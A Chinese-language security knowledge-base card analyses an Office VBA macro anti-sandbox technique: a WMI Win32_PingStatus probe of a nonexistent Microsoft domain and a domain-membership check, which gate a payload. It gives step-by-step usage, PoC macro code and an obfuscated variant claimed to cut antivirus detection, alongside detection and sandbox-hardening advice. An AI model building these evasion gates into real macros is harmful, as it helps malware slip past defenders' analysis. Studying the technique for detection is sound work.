---
id: code-analysis-reverse-anti-debug-vba-macro-wmi-pingstatus-fakenet-domain-check
title: VBA 宏反沙箱/反 FakeNet：用 WMI Win32_PingStatus 解析不存在的域（location.microsoft.com）并比对 userdomain 与 computername 判断是否入域，DNS/ICMP 流量由 wmiprvse.exe 发出
type: scenario
domain: code-analysis
path: code-analysis/reverse/anti-debug
technique: vba-macro-wmi-pingstatus-fakenet-domain-check
tags:
- code-analysis
- anti-debug
- anti-sandbox
- vba
- macro
- wmi
- win32_pingstatus
- fakenet
- domain-check
- evasion
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1417
  verified_at: '2026-12-20T10:09:58+08:00'
  notes: 已对照原文与 12 张截图核对：Win32_PingStatus 探 location.microsoft.com、userdomain/computername 比对、状态码比较按截图逻辑（0 与 >0 均置 False、仅 Else 置 True）、编码后 3/58 均一致；无未验证点
url: /docs/code-analysis/reverse/anti-debug/code-analysis-reverse-anti-debug-vba-macro-wmi-pingstatus-fakenet-domain-check/
draft: false
kb_aliases:
- VBA 宏反沙箱 FakeNet 检测
- Win32_PingStatus 探针
- location.microsoft.com 解析检查
- userdomain computername 域加入判断
- 宏环境门禁 WMI Ping
- macro anti-fakenet pingstatus
---

## 一句话结论

恶意 Office 宏在执行载荷前先做两道环境门禁：(1) 通过 WMI `Win32_PingStatus`（`ResolveAddressNames=True`）去解析并 ping 一个不存在的域名 `location.microsoft.com`——若能解析或 ping 通（`StatusCode = 0`），说明处在 FakeNet 这类对所有域名做模拟应答的沙箱网络里，宏就停止执行；(2) 比较 `Environ$("userdomain")` 与 `LCase(Environ$("computername"))`，相等说明机器在 workgroup、未加入域，同样不执行。只有两项都通过（非 FakeNet 且已入域）才继续；走 WMI 让 DNS/ICMP 流量的发起进程变成 `wmiprvse.exe` 而不是 `WINWORD.EXE`，使沙箱行为报告不把网络流量和 Office 进程关联起来。

## 原理

- **检查一：WMI `Win32_PingStatus` 反 FakeNet。** 宏里写：
  ```vb
  On Error Resume Next
  Set obj = GetObject("winmgmts:").Get("Win32_PingStatus.Address='location.microsoft.com',ResolveAddressNames=True")
  With obj
      If .StatusCode = 0 Then
          flag1 = False
      ElseIf .StatusCode > 0 Then
          flag1 = False
      Else
          flag1 = True
      End If
  End With
  ```
  `location.microsoft.com` 是一个并不存在的域名，正常环境里不该能解析、也不该 ping 得通；若它能被解析、或能 ping 通主机，说明处在 FakeNet 之类会劫持 DNS/ICMP 的沙箱模拟网络里。代码上 `StatusCode = 0`（ping 成功）与 `StatusCode > 0` 都置 False，只有取不到有效 `StatusCode`、落入 `Else` 时才置 True；外层 `On Error Resume Next` 让 WMI 调用抛错时静默继续，不弹错也不中断宏。
- **检查二：`userdomain` 与 `computername` 比对判断是否入域。**
  ```vb
  If Environ$("userdomain") = LCase(Environ$("computername")) Then
      flag2 = False
  Else
      flag2 = True
  End If
  ```
  `userdomain` 是当前用户所属域/workgroup 名（已入域时是域名），`computername` 是主机名：两者相同 ⇒ 这台机器是 workgroup 独立机（未加入 AD 域）；不同 ⇒ 已入域。真实企业目标多为域内主机，自动化沙箱/分析机通常是未入域的独立机，所以「相同即不执行」能把沙箱挡掉。
- **两项同时为 True 才继续**：`If flag1 = True And flag2 = True Then ...`，否则宏直接结束、不产生可疑子进程与外联。
- **为什么绕道 WMI**：VBA 直接做 DNS/ICMP 或 `Shell` 外联时，发起进程是 `WINWORD.EXE`，沙箱的行为报告会把网络流量归到 Office 进程身上；改用 WMI 的 `Win32_PingStatus` 后，DNS 解析与 ICMP 由 `wmiprvse.exe` 发出，样本在沙箱报告里能与 ICMP/DNS 流量「撇清关系」。文章称这套检查能绕过自动化沙箱系统。
- **叠加字符串混淆压低检出**：把 `winmgmts:`、`Win32_PingStatus.Address='location.microsoft.com',ResolveAddressNames=True`、`userdomain`、`computername` 等字面量都套上三位十进制 Rot 编码 + 月份命名解码函数（`GetObject(June("138124129128122128135134077"))`、`Environ$(June("136134120133119130128116124129"))`、`Environ$(June("118130128131136135120133129116128120"))`），状态码比较改写成算术式（`= 53 - 20 - 33` 即 0，`> 15 - 30 + 15` 即 0），样本 AV 检出降到 3/58。
- **代价**：`GetObject("winmgmts:")`/`.Get()`/`.Create` 仍是 WMI 查询与进程创建的静态特征（文章也承认防御者可据此检测）；反沙箱检查本身在人工分析时也是明显的恶意信号。

## 触发条件

- 目标为 Windows + Office 恶意文档（`.doc/.docm/.xls/.xlsm` 等），用户打开并启用宏（`Workbook_Open`/`Auto_Open` 等入口执行）。
- 宏运行环境有 WMI 服务（`winmgmts:` 可用，普通用户即可查询 `Win32_PingStatus`）。
- 攻击者假定真实目标已加入域（`userdomain ≠ computername`）且不在 FakeNet 之类模拟网络里；未入域的真实主机也会被误伤、不执行。
- 沙箱使用 FakeNet/通配应答 DNS 或未入域的独立工作机时，才会被这套检查挡住。

## 利用步骤

1. 在宏入口（先于 payload）插入检查一：`GetObject("winmgmts:").Get("Win32_PingStatus.Address='location.microsoft.com',ResolveAddressNames=True")`，按 `StatusCode` 置标志（`0` 或 `>0` 都判 False，仅取不到有效值时 True）。
2. 紧接检查二：`If Environ$("userdomain") = LCase(Environ$("computername")) Then flag2 = False Else flag2 = True`。
3. `If flag1 = True And flag2 = True Then` 才进入真正的载荷/进程创建逻辑，否则直接结束宏（不产生子进程与外联）。
4. 可把两段标志逻辑与全部字符串做编码混淆（月份命名解码函数、状态码算术化），进一步降低静态检出。
5. 验证：在 FakeNet 沙箱/未入域机器上宏静默不执行；在入域主机上继续执行载荷。

## PoC

```vb
Sub Workbook_Open()
    On Error Resume Next
    Dim pingObj, flag1, flag2

    ' 检查一：不存在的域若能解析/ping 通 → 疑似 FakeNet
    Set pingObj = GetObject("winmgmts:").Get("Win32_PingStatus.Address='location.microsoft.com',ResolveAddressNames=True")
    With pingObj
        If .StatusCode = 0 Then
            flag1 = False
        ElseIf .StatusCode > 0 Then
            flag1 = False
        Else
            flag1 = True
        End If
    End With

    ' 检查二：userdomain 与 computername 相同 → workgroup（未入域）
    If Environ$("userdomain") = LCase(Environ$("computername")) Then
        flag2 = False
    Else
        flag2 = True
    End If

    If flag1 = True And flag2 = True Then
        ' 继续：WMI Win32_Process.Create 等后续载荷
    End If
End Sub
```

```vb
' 混淆变体（同一逻辑）：字符串换成 Rot 编码 + 月份命名解码函数 June()，状态码比较算术化
If .StatusCode = 53 - 20 - 33 Then
    flag1 = False
ElseIf .StatusCode > 15 - 30 + 15 Then
    flag1 = False
Else
    flag1 = True
End If
If Environ$(June("136134120133119130128116124129")) = LCase(Environ$(June("118130128131136135120133129116128120"))) Then
    flag2 = False
Else
    flag2 = True
End If
If flag1 = True And flag2 = True Then
    ' ...
End If
```

## 变体与关联

- **同类反沙箱门禁**：[[code-analysis-reverse-anti-debug-macro-wmi-process-enum-tool-list-count-sandbox]]（VBA 宏用 WMI 枚举 `Win32_Process` 比对分析工具名单、进程数 < 40 判沙箱）、[[code-analysis-reverse-anti-debug-domain-join-vbox-driver-check]]（`NetGetJoinInformation` 判域加入 + VirtualBox 驱动文件）、[[pentest-initial-access-vba-macro-countrysetting-geofence]]（`Application.International(xlCountrySetting)` 国家码地域围栏）。
- **本卡引用的字符串混淆**：[[code-analysis-reverse-obfuscation-vba-char-shift-constant-always-true-if-dummy-function]]（VBA 字符减常数解码）、[[pentest-initial-access-vba-decimal-binary-char-array-toint16-obfuscation]]（数字字符码数组混淆）；同篇的「三位十进制 Rot 编码 + 月份命名解码函数」细节见 [[pentest-initial-access-vba-macro-rot19-decimal-month-named-decoder-obfuscation]]。
- **WMI 进程创建父进程脱链**：[[pentest-initial-access-office-macro-parent-dechaining-wmi-com-schtasks]]。
- **变体**：不存在的探针域名可换成任意仅沙箱会劫持的域名；域判断也可换成 `Win32_ComputerSystem.PartOfDomain`/`Domain`、`Win32_NTDomain`、DNS 后缀等；ICMP 探针也可换成 `Win32_Process`/`Ping` 之外的主机名解析类 WMI 调用。
- **边界**：WMI 不可用或被禁用时检查一的取值路径会变；真实主机若真的未入域会误伤不执行；FakeNet 类沙箱若对该域名返回 NXDOMAIN（而不是通配应答）即可绕过本检查；人工分析/动态调试可简单绕过（改环境变量、伪造域、把 WMI 调用返回值 patch 掉）。

## 检测与防御

- **检测**：Office 进程（WINWORD.EXE/EXCEL.EXE）触发 WMI 活动或 `Win32_PingStatus` 查询；`wmiprvse.exe` 出现对不存在域名的 DNS 查询/ICMP；宏源码出现 `GetObject("winmgmts:")`、`Win32_PingStatus`、`ResolveAddressNames`、`Environ$("userdomain")`/`computername` 组合；Sysmon/ETW WMI 事件与 Office 进程关联分析。
- **防御**：禁用/拦截来自互联网的宏（Block macros from internet）、受保护视图、ASR 规则阻断 Office 创建子进程；启用 WMI 审计（WMI-Activity 日志）；PowerShell/AMSI for Office。
- **沙箱加固**：分析 VM 伪装成已入域主机（改 `userdomain`/主机名或加入测试域）；DNS 对不存在的域名返回 NXDOMAIN 而不是通配应答；监测从 `wmiprvse.exe` 发出的异常外联/DNS 请求。
